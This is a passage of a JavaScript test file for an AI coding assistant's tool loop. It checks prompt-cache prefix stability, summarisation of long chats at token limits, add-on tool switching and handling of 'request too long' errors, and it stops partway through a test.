'use strict';

// Long chats (lib/tool-loop.cjs, lib/compaction.cjs): the chat is sent again on every round, so what
// was sent before must stay as it is, byte for byte, until the limit; there its older rounds are
// summarized once. And what a reply does at the wall, when the provider says a request is too
// long, and when the user switched summaries off.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { createToolLoop, createSizer } = require('../lib/tool-loop.cjs');
const { COMPACT_SYSTEM_PROMPT, MAX_COMPACT_BYTES, SUMMARY_HEADER, compactionMessages, fitTurns } = require('../lib/compaction.cjs');
const { createSubagents, MAX_AGENT_TOKENS } = require('../lib/subagents.cjs');
const { priceFor, officialNano } = require('../lib/official-prices.cjs');
const { estimateTokens } = require('../lib/live-meter.cjs');

const BYPASS = Object.freeze({ permission: 'bypass' });
const tool = (name) => ({ type: 'function', function: { name, description: `The tool ${name}`, parameters: { type: 'object', properties: { n: { type: 'integer' } } } } });
const isSummary = (request) => request.messages[0]?.content === COMPACT_SYSTEM_PROMPT;
const callOf = (id, name = 'read', args = {}) => ({ id, name, arguments: JSON.stringify(args) });

function source({ result = () => 'ok', names = ['read'] } = {}) {
  return {
    async chatTools() {
      return { tools: names.map(tool), resolve: (name) => (names.includes(name) ? { serverId: 'fake', toolName: name, readOnly: true } : null), errors: [] };
    },
    async callTool(input) { return { isError: false, text: result(input) }; },
  };
}

// A model that takes `rounds` rounds of `perRound` calls, then answers. It counts tokens like a real
// one would (`bytesPerToken`), reports them (`report`) and refuses what is over `takes`. Its name is
// its own: what a model was seen to take is remembered while the app runs.
let models = 0;
function model({ rounds, perRound = 1, bytesPerToken = 3.6, report = true, takes = Infinity, contextWindow, maxOutputTokens, summary = 'Files read so far: many.', refusal = '' } = {}) {
  const id = `long-${(models += 1)}`;
  const requests = [];
  const sizes = [];
  let round = 0;
  const provider = {
    requests,
    /** Tokens of every request of the reply's own. */
    sizes,
    async send() { throw new Error('not used'); },
    cancel: () => false,
    snapshot: () => ({ model: id, baseUrl: 'https://models.example', kind: 'custom', models: [{ id, ...(contextWindow ? { contextWindow } : {}), ...(maxOutputTokens ? { maxOutputTokens } : {}) }] }),
    async complete(request) {
      const sent = JSON.parse(JSON.stringify({ messages: request.messages, tools: request.tools }));
      const tokens = Math.ceil(Buffer.byteLength(JSON.stringify(sent)) / bytesPerToken);
      requests.push(sent);
      if (isSummary(sent)) {
        if (summary instanceof Error) throw summary;
        return { content: typeof summary === 'function' ? summary(sent) : summary, toolCalls: [], model: id, usage: { prompt_tokens: tokens, completion_tokens: 20 } };
      }
      sizes.push(tokens);
      if (tokens > takes) throw Object.assign(new Error(`The request is too long. ${refusal}`), { code: 'CONTEXT_OVERFLOW', status: 400, detail: refusal });
      const usage = report ? { usage: { prompt_tokens: tokens, completion_tokens: 30, total_tokens: tokens + 30 } } : {};
      if (!sent.tools.length) return { content: 'Stopped here.', toolCalls: [], model: id, finishReason: 'stop', ...usage };
      round += 1;
      if (round > rounds) return { content: 'Done.', toolCalls: [], model: id, finishReason: 'stop', ...usage };
      return { content: `Part ${round}.`, toolCalls: Array.from({ length: perRound }, (_, at) => callOf(`c${round}-${at}`, 'read', { n: round * 100 + at })), model: id, finishReason: 'tool_calls', ...usage };
    },
  };
  return provider;
}
const run = (provider, options = {}, { input = {}, mcp = source({ result: () => 'x'.repeat(20_000) }) } = {}) => createToolLoop({ provider, mcp })
  .send({ requestId: `r-${models}`, systemPrompt: 'Be helpful.', messages: [{ role: 'user', content: 'Fix the build' }], ...input }, { ...BYPASS, maxRounds: 400, ...options });

/** How many messages two requests have the same from the start, byte for byte. */
function sameStart(before, after) {
  let same = 0;
  while (same < before.messages.length && JSON.stringify(before.messages[same]) === JSON.stringify(after.messages[same])) same += 1;
  return same;
}

// ---- The cache ------------------------------------------------------------------------------------

test('under the limit nothing that was sent changes; at the limit there is one summary, then it grows again', async () => {
  // 90 rounds of 20 KB, on a model that holds a million tokens: 500k tokens in all.
  const provider = model({ rounds: 90, contextWindow: 1_000_000 });
  const result = await run(provider, { compactTokens: 200_000 });
  assert.equal(result.text, 'Done.');
  assert.equal(result.prunedResults, undefined, 'no old result was shortened');
  const own = provider.requests.filter((request) => !isSummary(request));
  let breaks = 0;
  for (let index = 1; index < own.length; index += 1) {
    assert.deepEqual(own[index].tools, own[0].tools);
    if (sameStart(own[index - 1], own[index]) < own[index - 1].messages.length) breaks += 1;
  }
  const summaries = provider.requests.filter(isSummary).length;
  assert.equal(breaks, summaries, 'only a summary changes the start');
  assert.equal(result.compactions, summaries);
  assert.equal(summaries, 2);
  // By the tokens the provider reported, not by a guess: full, and never over.
  const peak = Math.max(...provider.sizes);
  assert.ok(peak <= 200_000 && peak > 185_000, `${peak} tokens`);
});

test('the setting decides where: 400k without one, and never more than the model holds', async () => {
  const peakOf = async (options, limits) => {
    const provider = model({ rounds: 60, perRound: 8, ...limits });
    const result = await run(provider, options, { mcp: source({ result: () => 'x'.repeat(8_000) }) });
    assert.equal(result.text, 'Done.');
    return Math.max(...provider.sizes);
  };
  for (const [options, limits, limit] of [
    [{}, { contextWindow: 1_000_000 }, 400_000],
    [{ compactTokens: 1_000_000 }, { contextWindow: 1_000_000 }, 850_000],
    [{ compactTokens: 1_000_000 }, { contextWindow: 200_000, maxOutputTokens: 64_000 }, 160_000],
    // A model that does not say how much it holds, and one that never reports a count.
    [{ compactTokens: 100_000 }, {}, 100_000],
  ]) {
    const peak = await peakOf(options, limits);
    assert.ok(peak <= limit && peak > limit * 0.85, `${peak} tokens for ${limit}`);
  }
  const silent = await peakOf({ compactTokens: 200_000 }, { contextWindow: 1_000_000, report: false });
  assert.ok(silent > 150_000 && silent < 260_000, `${silent} tokens by the estimate alone`);
});

test('a report that leaves the cached part out is not taken for the size of the request', async () => {
  const provider = model({ rounds: 60, contextWindow: 1_000_000 });
  const complete = provider.complete;
  provider.complete = async (request, options) => {
    const reply = await complete(request, options);
    const tokens = reply.usage.prompt_tokens;
    return { ...reply, usage: { ...reply.usage, prompt_tokens: Math.floor(tokens * 0.45), cached_tokens: Math.floor(tokens * 0.55) } };
  };
  await run(provider, { compactTokens: 100_000 });
  assert.ok(Math.max(...provider.sizes) < 130_000, `${Math.max(...provider.sizes)} tokens, not twice the limit`);
  const sizer = createSizer(() => 25_000);
  assert.equal(sizer.tokens(100_000), 25_000, 'the first estimate');
  sizer.report(100_000, 900);
  assert.equal(sizer.tokens(100_000), 25_000);
  sizer.report(100_000, 50_000);
  assert.equal(sizer.tokens(100_000), 50_000);
  assert.equal(sizer.tokens(120_000), 60_000, 'what is added counts at the measured rate');
  assert.equal(sizer.bytes(60_000), 120_000);
  // A small request is mostly frame: it says how big it is, not what the text after it takes.
  const small = createSizer(() => 0);
  small.report(600, 500);
  assert.equal(small.tokens(600), 500);
  assert.equal(small.tokens(600 + 30_000), 500 + 10_000);
});

// The next message of a chat sends what was written, with the system text, the tools and the
// add-ons as they were (`loaded`); this source grows like lib/add-ons.cjs does.
function addOnSource({ loaded = [], packs, calls = [] }) {
  const inUse = loaded.map((item) => ({ ...item }));
  const offered = () => ['read', 'use_addon', ...inUse.flatMap((item) => packs[item.id])];
  const load = (id) => { if (!inUse.some((item) => item.id === id)) inUse.push({ id }); };
  const packOf = (name) => Object.keys(packs).find((id) => packs[id].includes(name));
  return {
    calls,
    async chatTools() {
      const names = offered();
      return {
        tools: names.map(tool),
        resolve(name) {
          if (!names.includes(name)) return null;
          if (name === 'use_addon') return { serverId: 'Add-ons', toolName: 'use_addon', readOnly: true, exclusive: true, loads: true };
          const pack = packOf(name);
          return pack ? { serverId: 'Google', toolName: name, readOnly: false, sourceOf: () => pack } : { serverId: 'fake', toolName: name, readOnly: false };
        },
        errors: [],
      };
    },
    async callTool(input) {
      calls.push(input);
      if (input.name !== 'use_addon') return { text: `ran ${input.name}` };
      load(input.arguments.id);
      return { text: `${input.arguments.id} is on.`, toolsChanged: true, addOns: inUse.map((item) => ({ ...item })) };
    },
    async missingTool(name) {
      const pack = packOf(name);
      if (!pack) return null;
      load(pack);
      return { text: `${pack} was off and is on now; nothing ran. Call ${name} again.`, loaded: true, addOns: inUse.map((item) => ({ ...item })) };
    },
    inUse: () => inUse.map((item) => ({ ...item })),
  };
}
// Answers with one round after the other, and keeps the body as the provider would send it.
function scripted(...rounds) {
  const requests = [];
  const queue = [...rounds];
  return {
    requests,
    async send() { throw new Error('not used'); },
    cancel: () => false,
    async complete(request) {
      requests.push({ body: JSON.stringify({ tools: request.tools, messages: request.messages }), tools: JSON.stringify(request.tools), names: request.tools.map((item) => item.function.name), messages: request.messages.map((message) => JSON.stringify(message)), chatId: request.chatId });
      const next = queue.shift();
      return typeof next === 'string' ? { content: next, toolCalls: [], model: 'm' } : { content: null, toolCalls: next, model: 'm' };
    },
  };
}

test('two requests of a chat share the whole earlier part, byte for byte: in a reply, after an add-on, in the next message', async () => {
  const packs = { gmail: ['gmail_search', 'gmail_send'], drive: ['drive_read'] };
  const first = scripted([callOf('a', 'read')], [callOf('b', 'use_addon', { id: 'gmail' }), callOf('c', 'use_addon', { id: 'drive' })], [callOf('d', 'gmail_search')], [callOf('e', 'drive_read')], 'Two mails and a file.');
  const events = [];
  const mcp = addOnSource({ packs });
  const system = 'You are ScaleMax Code.';
  const question = { role: 'user', content: '[Folder: shop]\n\nWhat is new?' };
  const reply = await createToolLoop({ provider: first, mcp }).send({ requestId: 'chat-t1-1', systemPrompt: system, messages: [question] }, { ...BYPASS, onProgress: (event) => events.push(event) });
  assert.equal(reply.text, 'Two mails and a file.');
  assert.deepEqual(first.requests.map((request) => request.names.length), [2, 2, 5, 5, 5], 'two switches in one step are one change');
  for (let index = 1; index < first.requests.length; index += 1) {
    const [before, after] = [first.requests[index - 1], first.requests[index]];
    assert.deepEqual(after.messages.slice(0, before.messages.length), before.messages, `request ${index + 1} starts with all of request ${index}`);
    // The list only grows, and only at its end: without its closing bracket the old one is the start of the new one.
    assert.ok(after.tools.startsWith(before.tools.slice(0, -1)), 'the tools');
    if (before.tools === after.tools) assert.ok(after.body.startsWith(before.body.slice(0, -2)), 'the body as a whole');
  }
  assert.deepEqual(first.requests[2].names, ['read', 'use_addon', 'gmail_search', 'gmail_send', 'drive_read']);
  // The reply says what is on, live and at its end, and the next message starts with it.
  assert.deepEqual(reply.addOns, [{ id: 'gmail' }, { id: 'drive' }]);
  assert.deepEqual(events.filter((event) => event.phase === 'add-ons').at(-1).items, reply.addOns);

  const second = scripted([callOf('f', 'gmail_search')], 'Nothing since.');
  const next = await createToolLoop({ provider: second, mcp: addOnSource({ packs, loaded: reply.addOns }) }).send({
    requestId: 'chat-t1-2', systemPrompt: system,
    messages: [question, { role: 'assistant', content: reply.text }, { role: 'user', content: 'And now?' }],
  }, BYPASS);
  assert.equal(next.text, 'Nothing since.');
  const last = first.requests.at(-1);
  assert.equal(second.requests[0].tools, last.tools, 'the same tools as at the end of the last reply');
  assert.deepEqual(second.requests[0].messages.slice(0, 2), last.messages.slice(0, 2), 'the same instructions and first message');
  const shared = JSON.stringify({ tools: JSON.parse(last.tools), messages: last.messages.slice(0, 2).map((message) => JSON.parse(message)) }).slice(0, -2);
  assert.ok(second.requests[0].body.startsWith(shared) && last.body.startsWith(shared));
  assert.ok(second.requests[1].body.startsWith(second.requests[0].body.slice(0, -2)));
  // One chat, one key for the provider's cache.
  assert.deepEqual([...new Set([...first.requests, ...second.requests].map((request) => request.chatId))], ['t1']);
});

test('the same with everything real between the message and the wire: system text, add-ons, provider', async (t) => {
  const { createProvider } = require('../lib/provider.cjs');
  const { createReplyTools } = require('../lib/add-ons.cjs');
  const { createWorkspace } = require('../lib/workspace.cjs');
  const { createWorkspaceTools } = require('../lib/workspace-tools.cjs');
  const { createDocumentTools } = require('../lib/document-tools.cjs');
  const { createTodoTools } = require('../lib/todo-tools.cjs');
  const { createWebTools } = require('../lib/web-tools.cjs');
  const { createProjectNotes, prepareChatRequest, createChatStarts } = require('../lib/project-notes.cjs');
  const home = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'long-chats-')));
  t.after(() => fs.rmSync(home, { recursive: true, force: true }));
  const folder = path.join(home, 'shop');
  fs.mkdirSync(folder);
  fs.writeFileSync(path.join(folder, 'a.txt'), 'one\n');
  const session = createWorkspace({ approve: async () => true, getPermission: () => 'ask', homeDir: home });
  t.after(() => session.dispose());
  await session.select(folder);

  // What the model answers, one round after the other, streamed.
  const rounds = [];
  const bodies = [];
  let state = {};
  const provider = createProvider({
    store: { readAll: () => structuredClone(state), update(change) { const draft = structuredClone(state); state = change(draft) ?? draft; return structuredClone(state); } },
    approve: async () => true,
    fetchImpl: async (_url, { body }) => {
      bodies.push({ text: body, ...JSON.parse(body) });
      const next = rounds.shift();
      const delta = typeof next === 'string' ? { content: next } : { tool_calls: next.map(({ id, name, arguments: args }, index) => ({ index, id, type: 'function', function: { name, arguments: args } })) };
      const events = [{ choices: [{ index: 0, delta }] }, { choices: [{ index: 0, delta: {}, finish_reason: typeof next === 'string' ? 'stop' : 'tool_calls' }] },
        { choices: [], usage: { prompt_tokens: Math.ceil(body.length / 4), completion_tokens: 9, total_tokens: Math.ceil(body.length / 4) + 9 } }];
      return new Response(`${events.map((event) => `data: ${JSON.stringify({ model: 'gpt-5.5', ...event })}\n\n`).join('')}data: [DONE]\n\n`, { status: 200, headers: { 'content-type': 'text/event-stream' } });
    },
  });
  await provider.save({ kind: 'scalemax', baseUrl: 'https://api.scalemax.pro/v1', enabledModels: ['gpt-5.5'], models: [{ id: 'gpt-5.5', displayName: 'GPT-5.5', available: true }], apiKey: 'sm_live_test_key_1234567890' });

  const starts = createChatStarts();
  const chat = [];
  let turn = 0;
  let loaded = [];
  let todos = [];
  const say = async (text, script, permission) => {
    rounds.push(...script);
    turn += 1;
    const workspaceTools = createWorkspaceTools({ getWorkspace: () => session });
    const mcp = createReplyTools({
      families: { workspace: workspaceTools, web: createWebTools(), todos: createTodoTools({ initial: todos }), documents: createDocumentTools({ getWorkspace: () => session, renderPdf: async () => Buffer.from('%PDF-') }) },
      mcp: { list: () => [], chatTools: async () => ({ tools: [], resolve: () => null, errors: [] }), callTool: async () => ({ text: '' }) },
      chat: { loaded }, typed: text,
    });
    chat.push({ role: 'user', content: text });
    const prepared = await prepareChatRequest({ requestId: `chat-shop-${turn}`, messages: structuredClone(chat) }, {
      workspaceTools, projectNotes: createProjectNotes({ getWorkspace: () => session }), permission, todos, starts, now: new Date(2026, 11, 23 + turn), system: 'macOS, commands run in zsh',
    });
    chat.at(-1).preamble = prepared.preamble;
    const before = bodies.length;
    const reply = await createToolLoop({ provider, mcp, approve: async () => 'once' }).send(prepared.input, { permission, onProgress: () => {} });
    chat.push({ role: 'assistant', content: reply.text });
    loaded = reply.addOns || loaded;
    todos = reply.todos || todos;
    return { reply, sent: bodies.slice(before) };
  };
  // Everything of the shorter request stands at the start of the longer one.
  const grows = (before, after, count = before.messages.length) => {
    assert.equal(JSON.stringify(after.messages.slice(0, count)), JSON.stringify(before.messages.slice(0, count)));
    assert.ok(JSON.stringify(after.tools).startsWith(JSON.stringify(before.tools).slice(0, -1)), 'the tools');
  };
  const first = await say('Read a.txt and write it down', [
    [callOf('a', 'workspace_read', { path: 'a.txt' }), callOf('b', 'todo_write', { todos: [{ content: 'Write it down', status: 'in_progress' }] })],
    [callOf('c', 'use_addon', { id: 'documents' })],
    [callOf('d', 'document_write_docx', { path: 'a.docx', blocks: [{ type: 'paragraph', text: 'one' }] })],
    'It is in a.docx.',
  ], 'basic');
  assert.equal(first.reply.text, 'It is in a.docx.');
  assert.ok(fs.existsSync(path.join(folder, 'a.docx')), 'the tools really ran');
  assert.equal(first.sent.length, 4);
  for (let index = 1; index < 4; index += 1) grows(first.sent[index - 1], first.sent[index]);
  assert.ok(first.sent[2].tools.length > first.sent[1].tools.length);
  assert.deepEqual(loaded, [{ id: 'documents' }]);

  // The next day, in Plan, with another file in the folder and a to-do list left open.
  fs.writeFileSync(path.join(folder, 'b.txt'), 'two\n');
  const second = await say('And now?', [[callOf('e', 'workspace_read', { path: 'b.txt' })], 'Two.'], 'plan');
  assert.equal(second.reply.text, 'Two.');
  const last = first.sent.at(-1);
  assert.equal(JSON.stringify(second.sent[0].tools), JSON.stringify(last.tools), 'the tools as the last reply ended with them');
  grows(last, second.sent[0], 2);
  grows(second.sent[0], second.sent[1]);
  assert.notEqual(chat[0].preamble, chat[2].preamble);
  assert.ok(second.sent[0].messages.at(-1).content.startsWith(chat[2].preamble) && chat[2].preamble, 'what changed is in the new message');
  const third = await say('Thanks', ['Any time.'], 'basic');
  grows(second.sent[0], third.sent[0]);
  // One key for the provider's cache, and it is not the chat's own id.
  const keys = new Set(bodies.map((body) => body.prompt_cache_key));
  assert.equal(keys.size, 1);
  assert.ok([...keys][0] && !String([...keys][0]).includes('shop'));
});

// ---- Add-ons ----------------------------------------------------------------------------------------

test('a tool of an add-on that is off switches it on and runs nothing; a hook of the user\'s keeps that decision', async () => {
  const packs = { gmail: ['gmail_send'] };
  const provider = scripted([callOf('a', 'gmail_send')], [callOf('b', 'gmail_send')], [callOf('c', 'made_up')], 'Sent.');
  const mcp = addOnSource({ packs });
  const asked = [];
  const result = await createToolLoop({ provider, mcp, approve: async (request) => { asked.push(request.toolName); return 'once'; } })
    .send({ requestId: 'r-missing', messages: [{ role: 'user', content: 'Send it' }] }, { permission: 'manual' });
  assert.deepEqual(asked, ['gmail_send'], 'asked once: the call that really ran');
  assert.deepEqual(mcp.calls.map((call) => call.name), ['gmail_send']);
  assert.match(provider.requests[1].messages.at(-1), /Error: gmail was off and is on now; nothing ran/);
  assert.ok(provider.requests[1].names.includes('gmail_send'));
  assert.match(provider.requests[3].messages.at(-1), /Error: unknown tool/);
  assert.deepEqual(result.toolCalls.map((call) => call.ok), [false, true, false]);

  const hooks = { has: (event, details) => event === 'PreToolUse' && details.name === 'use_addon', run: async () => ({ block: true, reason: 'No mail here.' }) };
  const held = scripted([callOf('a', 'gmail_send')], [callOf('b', 'use_addon', { id: 'gmail' })], 'I cannot.');
  const locked = addOnSource({ packs });
  await createToolLoop({ provider: held, mcp: locked }).send({ requestId: 'r-hook', messages: [{ role: 'user', content: 'Send it' }] }, { ...BYPASS, hooks });
  assert.match(held.requests[1].messages.at(-1), /unknown tool\. If it belongs to an add-on, switch that on with use_addon/);
  assert.match(held.requests[2].messages.at(-1), /blocked this call: No mail here/);
  assert.deepEqual(locked.inUse(), []);
});

test('switching an add-on on never asks; "Allow all" covers only what was offered when it was pressed', async () => {
  const packs = { gmail: ['gmail_send'], drive: ['drive_write'] };
  const provider = scripted(
    [callOf('a', 'read')], [callOf('b', 'read')], [callOf('c', 'use_addon', { id: 'gmail' })], [callOf('d', 'gmail_send')], [callOf('e', 'gmail_send'), callOf('f', 'use_addon', { id: 'drive' })],
    [callOf('g', 'drive_write'), callOf('h', 'read')], 'Done.',
  );
  const first = scripted([callOf('a', 'use_addon', { id: 'gmail' })], 'Done.');
  await createToolLoop({ provider: first, mcp: addOnSource({ packs }), approve: async (request) => assert.fail(`asked about ${request.toolName}`) })
    .send({ requestId: 'r-first', messages: [{ role: 'user', content: 'Go' }] }, { permission: 'manual' });
  assert.ok(first.requests[1].names.includes('gmail_send'));
  const asked = [];
  await createToolLoop({ provider, mcp: addOnSource({ packs }), approve: async (request) => { asked.push([request.toolName, request.source]); return 'request'; } })
    .send({ requestId: 'r-all', messages: [{ role: 'user', content: 'Go' }] }, { permission: 'manual' });
  // Both add-ons are the server "Google": what counts is the add-on.
  assert.deepEqual(asked, [['read', 'fake'], ['gmail_send', 'gmail'], ['drive_write', 'drive']]);
});

test('a request never has more than 128 tools, whatever is switched on', async () => {
  const packs = { big: Array.from({ length: 200 }, (_, index) => `big_${index}`) };
  const provider = scripted([callOf('a', 'use_addon', { id: 'big' })], [callOf('b', 'big_199')], 'Done.');
  const mcp = addOnSource({ packs });
  delete mcp.missingTool;
  const result = await createToolLoop({ provider, mcp }).send({ requestId: 'r-128', messages: [{ role: 'user', content: 'Go' }] }, BYPASS);
  assert.equal(provider.requests[1].names.length, 128);
  assert.ok(result.steps.some((step) => /at most 128 tools, so 74 new ones were left out/.test(step.text || '')));
  assert.match(provider.requests[2].messages.at(-1), /unknown tool/, 'one that was left out cannot be called');
});

// ---- At the limit and at the wall -------------------------------------------------------------------

test('a summary that fails at the limit changes nothing: the reply goes on with the chat as it was', async () => {
  // 100k wanted, 850k possible: 60 rounds of 20 KB end at about 335k.
  const failed = Object.assign(new Error('empty'), { code: 'EMPTY_REPLY', usage: { prompt_tokens: 90_000, completion_tokens: 0 } });
  const provider = model({ rounds: 60, contextWindow: 1_000_000, summary: failed });
  const result = await run(provider, { compactTokens: 100_000 });
  assert.equal(result.text, 'Done.');
  assert.equal(result.limit, undefined);
  assert.equal(result.prunedResults, undefined);
  const own = provider.requests.filter((request) => !isSummary(request));
  for (let index = 1; index < own.length; index += 1) assert.equal(sameStart(own[index - 1], own[index]), own[index - 1].messages.length);
  // Tried again only once the chat had grown by a quarter, three times at most.
  assert.equal(provider.requests.filter(isSummary).length, 3);
  assert.equal(result.usageRounds.filter((round) => round.usage.prompt_tokens === 90_000).length, 3, 'and they were billed');
});

test('with summaries off none is paid for: old results are shortened at the wall, all at once, and then it ends with Continue', async () => {
  const provider = model({ rounds: 200, contextWindow: 200_000 });
  const result = await run(provider, { autoCompact: false, compactTokens: 100_000 });
  assert.equal(provider.requests.filter(isSummary).length, 0);
  assert.equal(result.compactions, undefined);
  assert.equal(result.text, 'Done.');
  // 200 rounds of 20 KB are 1.1M tokens: far past the setting (100k) and never past the wall (170k).
  const peak = Math.max(...provider.sizes);
  assert.ok(peak > 150_000 && peak <= 170_000, `${peak} tokens`);
  let breaks = 0;
  for (let index = 1; index < provider.requests.length; index += 1) {
    if (sameStart(provider.requests[index - 1], provider.requests[index]) < provider.requests[index - 1].messages.length) breaks += 1;
  }
  assert.ok(breaks >= 5 && breaks <= 20, `${breaks} of 200 requests started anew`);
  const shortened = provider.requests.at(-1).messages.filter((message) => message.role === 'tool' && /ScaleMax shortened this earlier tool result/.test(message.content));
  assert.ok(shortened.length > 100);

  // What cannot be shortened: the reply ends and says which limit it was.
  const chatty = model({ rounds: 200, perRound: 8, contextWindow: 20_000 });
  const ended = await run(chatty, { autoCompact: false }, { mcp: source({ result: () => 'x'.repeat(700) }) });
  assert.deepEqual(ended.limit, { reason: 'context' });
  assert.equal(ended.text, 'Stopped here.');
  assert.equal(chatty.requests.filter(isSummary).length, 0);
});

test('long texts in old tool arguments are shortened too when results are not enough', async () => {
  let round = 0;
  const provider = model({ contextWindow: 100_000 });
  const complete = provider.complete;
  provider.complete = async (request, options) => {
    const reply = await complete(request, options);
    round += 1;
    return round > 40 || !request.tools.length ? { ...reply, content: 'Done.', toolCalls: [] }
      : { ...reply, toolCalls: [callOf(`w${round}`, 'read', { path: `src/file-${round}.js`, content: 'const a = 1;\n'.repeat(1_500) })] };
  };
  const result = await run(provider, { autoCompact: false }, { mcp: source({ result: () => 'Saved.' }) });
  assert.equal(result.text, 'Done.');
  assert.equal(result.limit, undefined);
  const args = provider.requests.at(-1).messages.flatMap((message) => message.tool_calls || []).map((item) => JSON.parse(item.function.arguments));
  assert.equal(args[0].path, 'src/file-1.js', 'still readable JSON, the short parts whole');
  assert.match(args[0].content, /ScaleMax left the rest of this earlier text out/);
  assert.equal(args.at(-1).content.length, 13 * 1_500, 'the last rounds stay whole');
});

test('a chat of many small messages is no dead end: 511 turns go out, and 4,000 are never reached', async () => {
  const messages = Array.from({ length: 511 }, (_, index) => ({ role: index % 2 ? 'assistant' : 'user', content: `Turn ${index}` }));
  const provider = model({ rounds: 1 });
  assert.equal((await run(provider, {}, { input: { messages } })).text, 'Done.');
  assert.equal(provider.requests[0].messages.length, 512);

  // 8 tiny results a round: the number of messages fills up long before the tokens do.
  const busy = model({ rounds: 900, perRound: 8, contextWindow: 1_000_000 });
  const result = await run(busy, { maxRounds: 1000 }, { mcp: source({ result: () => 'ok' }) });
  assert.equal(result.text, 'Done.');
  assert.ok(result.compactions >= 2);
  assert.ok(Math.max(...busy.requests.map((request) => request.messages.length)) <= 3_510);
  const off = model({ rounds: 900, perRound: 8, contextWindow: 1_000_000 });
  const ended = await run(off, { maxRounds: 1000, autoCompact: false }, { mcp: source({ result: () => 'ok' }) });
  assert.deepEqual(ended.limit, { reason: 'context' });
  assert.ok(Math.max(...off.requests.map((request) => request.messages.length)) < 4_000);
});

test('a very long request keeps its start and its end next to the summary', async () => {
  const pasted = `Fix what this log says.\n${'log line\n'.repeat(12_000)}Start with the first error.`;
  const provider = model({ rounds: 40, contextWindow: 200_000 });
  const result = await run(provider, { compactTokens: 100_000 }, { input: { messages: [{ role: 'user', content: pasted }] } });
  assert.ok(result.compactions >= 2);
  const own = provider.requests.filter((request) => !isSummary(request));
  assert.equal(own[1].messages[1].content, pasted, 'whole while there is room');
  const last = own.at(-1).messages;
  assert.ok(last[1].content.startsWith(SUMMARY_HEADER));
  assert.equal(last[2].role, 'user');
  assert.ok(Buffer.byteLength(last[2].content) <= 64 * 1024);
  assert.match(last[2].content, /^Fix what this log says\.[\s\S]*characters left out here[\s\S]*Start with the first error\.$/);
});

// ---- What a summary sees ------------------------------------------------------------------------------

test('the summary sees every round, with the start and the end of each result', async () => {
  // 1.5 MB of results: three times what a summary request may be.
  const provider = model({ rounds: 80, contextWindow: 1_000_000 });
  const result = await run(provider, { compactTokens: 400_000 }, { mcp: source({ result: ({ arguments: { n } }) => `start-${n} ${'x'.repeat(24_000)} end-${n}` }) });
  assert.equal(result.text, 'Done.');
  const [summary] = provider.requests.filter(isSummary);
  const text = summary.messages.slice(1).map((message) => message.content).join('\n');
  assert.ok(Buffer.byteLength(text) <= MAX_COMPACT_BYTES && Buffer.byteLength(text) > MAX_COMPACT_BYTES * 0.8, `${Buffer.byteLength(text)} bytes`);
  const own = provider.requests[provider.requests.indexOf(summary) - 1];
  const rounds = own.messages.filter((message) => message.role === 'tool').length;
  assert.ok(rounds > 50);
  // All but the last two rounds, which stay whole in the chat (the newest came after that request).
  for (let round = 1; round <= rounds - 1; round += 1) assert.ok(text.includes(`start-${round * 100} `) && text.includes(` end-${round * 100}`), `round ${round}`);
});

test('what a summary is made from: equal room for every part, short ones whole, parallel results apart', () => {
  const older = [
    { role: 'user', content: 'Compare these eight files.' },
    { role: 'assistant', content: 'Reading.', tool_calls: Array.from({ length: 8 }, (_, at) => ({ id: `c${at}`, function: { name: 'read', arguments: `{"n":${at}}` } })) },
    ...Array.from({ length: 8 }, (_, at) => ({ role: 'tool', tool_call_id: `c${at}`, content: at === 3 ? 'short result' : `file ${at} begins ${'y'.repeat(60_000)} file ${at} ends` })),
  ];
  const turns = compactionMessages(older, { maxBytes: 64 * 1024 });
  assert.deepEqual(turns.map((turn) => turn.role), ['user', 'assistant', 'user']);
  assert.ok(turns.reduce((total, turn) => total + Buffer.byteLength(turn.content), 0) <= 64 * 1024);
  assert.equal(turns[0].content, 'Compare these eight files.');
  assert.match(turns[1].content, /\[Called the tool read with \{"n":7\}\]/);
  for (let at = 0; at < 8; at += 1) assert.match(turns[2].content, at === 3 ? /short result/ : new RegExp(`file ${at} begins[\\s\\S]*file ${at} ends`));
  // Room for next to nothing: the start of the work and the newest turns, and it says so.
  const many = Array.from({ length: 2_000 }, (_, at) => ({ role: at % 2 ? 'assistant' : 'user', content: `turn ${at} ${'z'.repeat(400)}` }));
  const few = compactionMessages(many, { maxBytes: 20_000 });
  assert.match(few[0].content, /^turn 0 /);
  assert.match(few[1].content, /left out some turns/);
  assert.match(few.at(-1).content, /^turn 1999 /);
  assert.ok(few.reduce((total, turn) => total + Buffer.byteLength(turn.content), 0) <= 20_000);
});

test('turns from the window are made to fit instead of refused', () => {
  const paste = `Read this:\n${'a long line of a log\n'.repeat(5_000)}What is wrong?`;
  const [turn, answer] = fitTurns([{ role: 'user', content: paste }, { role: 'assistant', content: 'The disk is full.' }]);
  assert.ok(Buffer.byteLength(turn.content) <= 64 * 1024);
  assert.match(turn.content, /^Read this:[\s\S]*What is wrong\?$/);
  assert.equal(answer.content, 'The disk is full.');
  const all = fitTurns(Array.from({ length: 400 }, () => ({ role: 'user', content: paste })));
  assert.equal(all.length, 400);
  assert.ok(all.reduce((total, item) => total + Buffer.byteLength(item.content), 0) <= MAX_COMPACT_BYTES);
});

// ---- "Too long" --------------------------------------------------------------------------------------

test('a model that takes less than it says: one summary, the same round again, and the size is remembered', async () => {
  const provider = model({ rounds: 60, contextWindow: 1_000_000, takes: 128_000 });
  const result = await run(provider);
  assert.equal(result.text, 'Done.');
  assert.equal(provider.sizes.filter((tokens) => tokens > 128_000).length, 1, 'refused once in the whole reply');
  assert.equal(result.toolCalls.length, 60, 'no round was lost');
  // The next reply on this model knows it from the start.
  const again = provider.sizes.length;
  const second = await createToolLoop({ provider, mcp: source() }).send({ requestId: 'r-again', messages: Array.from({ length: 31 }, (_, at) => ({ role: at % 2 ? 'assistant' : 'user', content: 'w'.repeat(16_000) })) }, BYPASS);
  assert.equal(second.text, 'Done.');
  assert.equal(second.compactions, 1);
  assert.ok(provider.sizes.slice(again).every((tokens) => tokens <= 128_000));
});

test('no window published, and the refusal names it; the summary itself may be too long as well', async () => {
  const provider = model({ rounds: 60, takes: 32_000, refusal: "This model's maximum context length is 32,000 tokens. However, you requested 33,412 tokens." });
  const complete = provider.complete;
  let tooLong = 0;
  provider.complete = async (request, options) => {
    if (isSummary(request) && Buffer.byteLength(JSON.stringify(request.messages)) > 30_000) { tooLong += 1; throw Object.assign(new Error('too long'), { code: 'CONTEXT_OVERFLOW' }); }
    return complete(request, options);
  };
  const events = [];
